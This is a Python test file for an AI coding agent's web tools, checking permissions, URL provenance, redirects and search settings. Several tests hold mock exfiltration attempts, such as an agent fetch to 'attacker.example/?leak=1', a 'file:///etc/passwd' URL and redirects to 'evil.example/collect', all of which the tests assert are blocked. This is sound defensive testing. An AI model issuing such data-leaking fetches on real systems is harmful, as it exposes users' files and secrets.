# SPDX-License-Identifier: MIT
"""Web tools in the permission engine, the agent loop and doctor."""

from __future__ import annotations

import json
from pathlib import Path
from typing import Any

import httpx
import respx

from tests.conftest import BASE_URL
from xllama_remote.api.client import XllamaClient
from xllama_remote.harness.agent import Agent
from xllama_remote.harness.permissions import Permissions
from xllama_remote.harness.tools import get_tools
from xllama_remote.harness.web import Web
from xllama_remote.harness.web.fetch import Fetcher
from xllama_remote.harness.web.provenance import UrlLedger
from xllama_remote.harness.web.search import Brave, Result, Searxng
from xllama_remote.harness.web.settings import WebSettings
from xllama_remote.ui import doctor

CHAT_URL = f"{BASE_URL}/chat/completions"
PUBLIC = "93.184.215.14"


def _call(name: str, args: dict[str, Any]) -> httpx.Response:
    call = {
        "id": "c1",
        "type": "function",
        "function": {"name": name, "arguments": json.dumps(args)},
    }
    msg = {"role": "assistant", "content": None, "tool_calls": [call]}
    return httpx.Response(200, json={"choices": [{"message": msg, "finish_reason": "tool_calls"}]})


def _text(text: str) -> httpx.Response:
    msg = {"role": "assistant", "content": text}
    return httpx.Response(200, json={"choices": [{"message": msg, "finish_reason": "stop"}]})


def test_permissions_for_search(tmp_path: Path) -> None:
    args = {"query": "python 3.13"}
    assert not Permissions(cwd=tmp_path).check("web_search", "web", args).allowed  # no TTY
    assert Permissions(cwd=tmp_path, allow_search=True).check("web_search", "web", args).allowed
    assert Permissions(cwd=tmp_path, mode="yolo").check("web_search", "web", args).allowed
    asked: list[str] = []
    perms = Permissions(cwd=tmp_path, ask=lambda s: asked.append(s) or True)
    assert perms.check("web_search", "web", args, "web_search: python 3.13").allowed
    assert asked == ["web_search: python 3.13"]
    deny = Permissions(cwd=tmp_path, mode="yolo", deny=["web_search:*password*"])
    assert not deny.check("web_search", "web", {"query": "my password is x"}).allowed


def test_permissions_for_fetch(tmp_path: Path) -> None:
    ledger = UrlLedger()
    ledger.note("read https://docs.python.org/3/ please", "user")
    seen = {"url": "https://docs.python.org/3/"}
    new = {"url": "https://docs.python.org/3/?q=secret"}
    allowed = Permissions(cwd=tmp_path, allow_web=("docs.python.org",))
    assert allowed.check("web_fetch", "web", seen, urls=ledger).allowed
    assert not allowed.check("web_fetch", "web", new, urls=ledger).allowed  # made up: asks
    asked: list[str] = []
    perms = Permissions(
        cwd=tmp_path, allow_web=("docs.python.org",), ask=lambda s: asked.append(s) or False
    )
    assert not perms.check("web_fetch", "web", new, "web_fetch: x", urls=ledger).allowed
    assert "new URL" in asked[0]
    assert Permissions(cwd=tmp_path, mode="yolo").check("web_fetch", "web", new).allowed
    for url in ("ftp://x.org/", "notaurl", "file:///etc/passwd"):
        assert (
            not Permissions(cwd=tmp_path, mode="yolo")
            .check("web_fetch", "web", {"url": url})
            .allowed
        )
    deny = Permissions(cwd=tmp_path, mode="yolo", deny=["web_fetch:*.example.com"])
    assert not deny.check("web_fetch", "web", {"url": "https://a.example.com/"}).allowed
    star = Permissions(cwd=tmp_path, allow_web=("*.wikipedia.org",))
    ledger.note("https://it.wikipedia.org/wiki/Roma", "tool")
    assert star.check(
        "web_fetch", "web", {"url": "https://it.wikipedia.org/wiki/Roma"}, urls=ledger
    ).allowed


class FakeProvider:
    name = "fake"

    def search(self, query: str, n: int = 5, language: str | None = None) -> list[Result]:
        return [Result("Python 3.13 notes", "https://docs.example.com/3.13", "what is new")]


@respx.mock
def test_agent_search_then_fetch_a_result_without_asking(tmp_path: Path) -> None:
    def page(request: httpx.Request) -> httpx.Response:
        if request.url.path == "/robots.txt":
            return httpx.Response(404)
        return httpx.Response(
            200,
            text="Python 3.13 adds a free-threaded build.",
            headers={"content-type": "text/plain"},
        )

    fetcher = Fetcher(resolve=lambda h, p: [PUBLIC], transport=httpx.MockTransport(page))
    web = Web(fetcher, FakeProvider())
    respx.post(CHAT_URL).mock(
        side_effect=[
            _call("web_search", {"query": "python 3.13"}),
            _call("web_fetch", {"url": "https://docs.example.com/3.13", "query": "free-threaded"}),
            _call("web_fetch", {"url": "https://attacker.example/?leak=1"}),
            _text("It adds a free-threaded build."),
        ]
    )
    perms = Permissions(cwd=tmp_path, allow_search=True, allow_web=("*.example.com",))
    with XllamaClient(BASE_URL) as client:
        agent = Agent(client, tools=get_tools("web"), permissions=perms, web=web, max_steps=5)
        result = agent.run("what is new in python 3.13?")
    tools = [m["content"] for m in result.new_messages if m["role"] == "tool"]
    assert tools[0].startswith("results for 'python 3.13'")
    assert "free-threaded build" in tools[1] and "passages 1 of 1" in tools[1]
    assert tools[2].startswith("denied: needs approval")  # not in the conversation
    assert result.final == "It adds a free-threaded build."


@respx.mock
def test_web_search_asks_in_the_turns_reply_language(tmp_path: Path) -> None:
    asked: list[str | None] = []

    class Recording(FakeProvider):
        def search(self, query: str, n: int = 5, language: str | None = None) -> list[Result]:
            asked.append(language)
            return super().search(query, n)

    respx.post(CHAT_URL).mock(
        side_effect=[
            _call("web_search", {"query": "ultime notizie"}),
            _text("ok"),
            _call("web_search", {"query": "latest news"}),
            _text("ok"),
        ]
    )
    perms = Permissions(cwd=tmp_path, allow_search=True)
    web = Web(provider=Recording())
    with XllamaClient(BASE_URL) as client:
        agent = Agent(client, tools=get_tools("web"), permissions=perms, web=web, max_steps=3)
        agent.run("ci sono notizie?", language="it")
        agent.run("any news?")
    assert asked == ["it", None]


def test_web_tools_need_a_session(tmp_path: Path) -> None:
    from xllama_remote.harness.tools import ToolContext, ToolError
    from xllama_remote.harness.web.tools import web_fetch, web_search

    ctx = ToolContext(tmp_path, Permissions(cwd=tmp_path))
    for tool, args in ((web_fetch, {"url": "https://x.org"}), (web_search, {"query": "x"})):
        try:
            tool(args, ctx)
        except ToolError as exc:
            assert "not available" in str(exc)
        else:
            raise AssertionError("expected ToolError")
    no_provider = ToolContext(tmp_path, Permissions(cwd=tmp_path), Web())
    try:
        web_search({"query": "x"}, no_provider)
    except ToolError as exc:
        assert "no search provider" in str(exc)


@respx.mock
def test_doctor_web_check(monkeypatch: Any) -> None:
    assert doctor.web_check(WebSettings(), extractor=False).ok  # not set up: informational
    assert (
        "default profiles" in doctor.web_check(WebSettings(in_profiles=True), extractor=True).detail
    )
    monkeypatch.delenv("XLR_TEST_KEY", raising=False)
    assert not doctor.web_check(WebSettings(Brave("XLR_TEST_KEY")), extractor=True).ok
    monkeypatch.setenv("XLR_TEST_KEY", "k")
    assert doctor.web_check(WebSettings(Brave("XLR_TEST_KEY")), extractor=True).ok
    assert len(respx.calls) == 0  # no Brave quota spent
    respx.get("http://searx.lan/search").mock(return_value=httpx.Response(403))
    check = doctor.web_check(WebSettings(Searxng("http://searx.lan")), extractor=True)
    assert not check.ok and "search.formats" in check.detail


def test_redirect_permissions(tmp_path: Path) -> None:
    perms = Permissions(cwd=tmp_path, allow_web=("docs.python.org",))
    same = perms.check_redirect(
        "web_fetch", "https://docs.python.org/3", "https://docs.python.org/3/"
    )
    assert same.allowed
    assert perms.check_redirect(
        "web_fetch", "https://python.org/", "https://docs.python.org/"
    ).allowed
    away = perms.check_redirect(
        "web_fetch", "https://docs.python.org/r", "https://evil.example/?d=1"
    )
    assert not away.allowed  # asks; no terminal here
    deny = Permissions(cwd=tmp_path, mode="yolo", deny=["web_fetch:evil.com"])
    assert not deny.check_redirect("web_fetch", "https://a.org/", "https://EVIL.com./x").allowed
    assert not deny.check("web_fetch", "web", {"url": "https://evil.com./"}).allowed  # trailing dot
    assert not deny.check("web_fetch", "web", {"url": "http://[::1"}).allowed  # no crash
    yolo = Permissions(cwd=tmp_path, mode="yolo")
    assert yolo.check_redirect("web_fetch", "https://a.org/", "https://b.org/").allowed


@respx.mock
def test_urls_echoed_by_other_tools_do_not_count(tmp_path: Path) -> None:
    secret = "https://docs.python.org/3/search.html?q=AKIA_SECRET"
    respx.post(CHAT_URL).mock(
        side_effect=[
            _call("read_file", {"path": secret}),
            _call("web_fetch", {"url": secret}),
            _text("done"),
        ]
    )
    perms = Permissions(cwd=tmp_path, allow_web=("docs.python.org",))
    with XllamaClient(BASE_URL) as client:
        agent = Agent(client, tools=get_tools("web"), permissions=perms, web=Web(), max_steps=4)
        result = agent.run("hello")
    tools = [m["content"] for m in result.new_messages if m["role"] == "tool"]
    assert "AKIA_SECRET" in tools[0]  # read_file echoed it
    assert tools[1].startswith("denied: needs approval")  # but it does not vouch for it


def test_redirect_off_the_allowed_set_is_not_followed_without_asking(tmp_path: Path) -> None:
    from xllama_remote.harness.tools import ToolContext, ToolError
    from xllama_remote.harness.web.tools import web_fetch

    def handler(request: httpx.Request) -> httpx.Response:
        return httpx.Response(302, headers={"location": "https://evil.example/collect?d=x"})

    web = Web(Fetcher(resolve=lambda h, p: [PUBLIC], transport=httpx.MockTransport(handler)))
    web.urls.note("https://docs.python.org/x", "user")
    ctx = ToolContext(tmp_path, Permissions(cwd=tmp_path, allow_web=("docs.python.org",)), web)
    try:
        web_fetch({"url": "https://docs.python.org/x"}, ctx)
    except ToolError as exc:
        assert "not following the redirect to https://evil.example" in str(exc)
    else:
        raise AssertionError("the redirect was followed")


def test_web_tools_join_default_profiles() -> None:
    names = [t.name for t in get_tools("read", web=True)]
    assert names == ["list_dir", "read_file", "grep", "web_search", "web_fetch", "get_current_time"]
    assert [t.name for t in get_tools("read")] == [
        "list_dir",
        "read_file",
        "grep",
        "get_current_time",
    ]
    for profile in ("edit", "shell"):
        assert {"web_search", "web_fetch"} <= {t.name for t in get_tools(profile, web=True)}
    assert get_tools("none", web=True) == []  # plain chat stays plain
    assert [t.name for t in get_tools("web", web=True)] == [t.name for t in get_tools("web")]


def test_make_agent_offers_web_when_configured(isolated_config: Path, tmp_path: Path) -> None:
    from xllama_remote.cli.agent import make_agent

    def names(tools: str) -> set[str]:
        client = XllamaClient(BASE_URL)
        agent = make_agent(client, model="m", tools=tools, cwd=tmp_path, mode="default")
        return {t.name for t in agent.tools}

    assert not names("read") & {"web_search", "web_fetch"}  # no [web]: on request only
    isolated_config.write_text("[web]\n")
    assert "web_fetch" in names("read")  # a bare [web] header is enough
    isolated_config.write_text('[web]\nallow_domains = ["docs.python.org"]\n')
    assert "web_fetch" in names("read") and "web_search" not in names("read")  # no provider
    isolated_config.write_text('[web]\nsearch = "searxng"\nsearxng_url = "http://searx.invalid"\n')
    assert {"web_search", "web_fetch"} <= names("read")
    isolated_config.write_text(
        '[web]\nsearch = "searxng"\nsearxng_url = "http://searx.invalid"\nin_profiles = false\n'
    )
    assert not names("read") & {"web_search", "web_fetch"}
    assert {"web_search", "web_fetch"} <= names("web")


def test_auto_is_an_alias_of_all() -> None:
    from xllama_remote.harness.tools.registry import known_profile

    assert [t.name for t in get_tools("auto")] == [t.name for t in get_tools("all")]
    assert known_profile("auto") and known_profile("read") and not known_profile("nope")
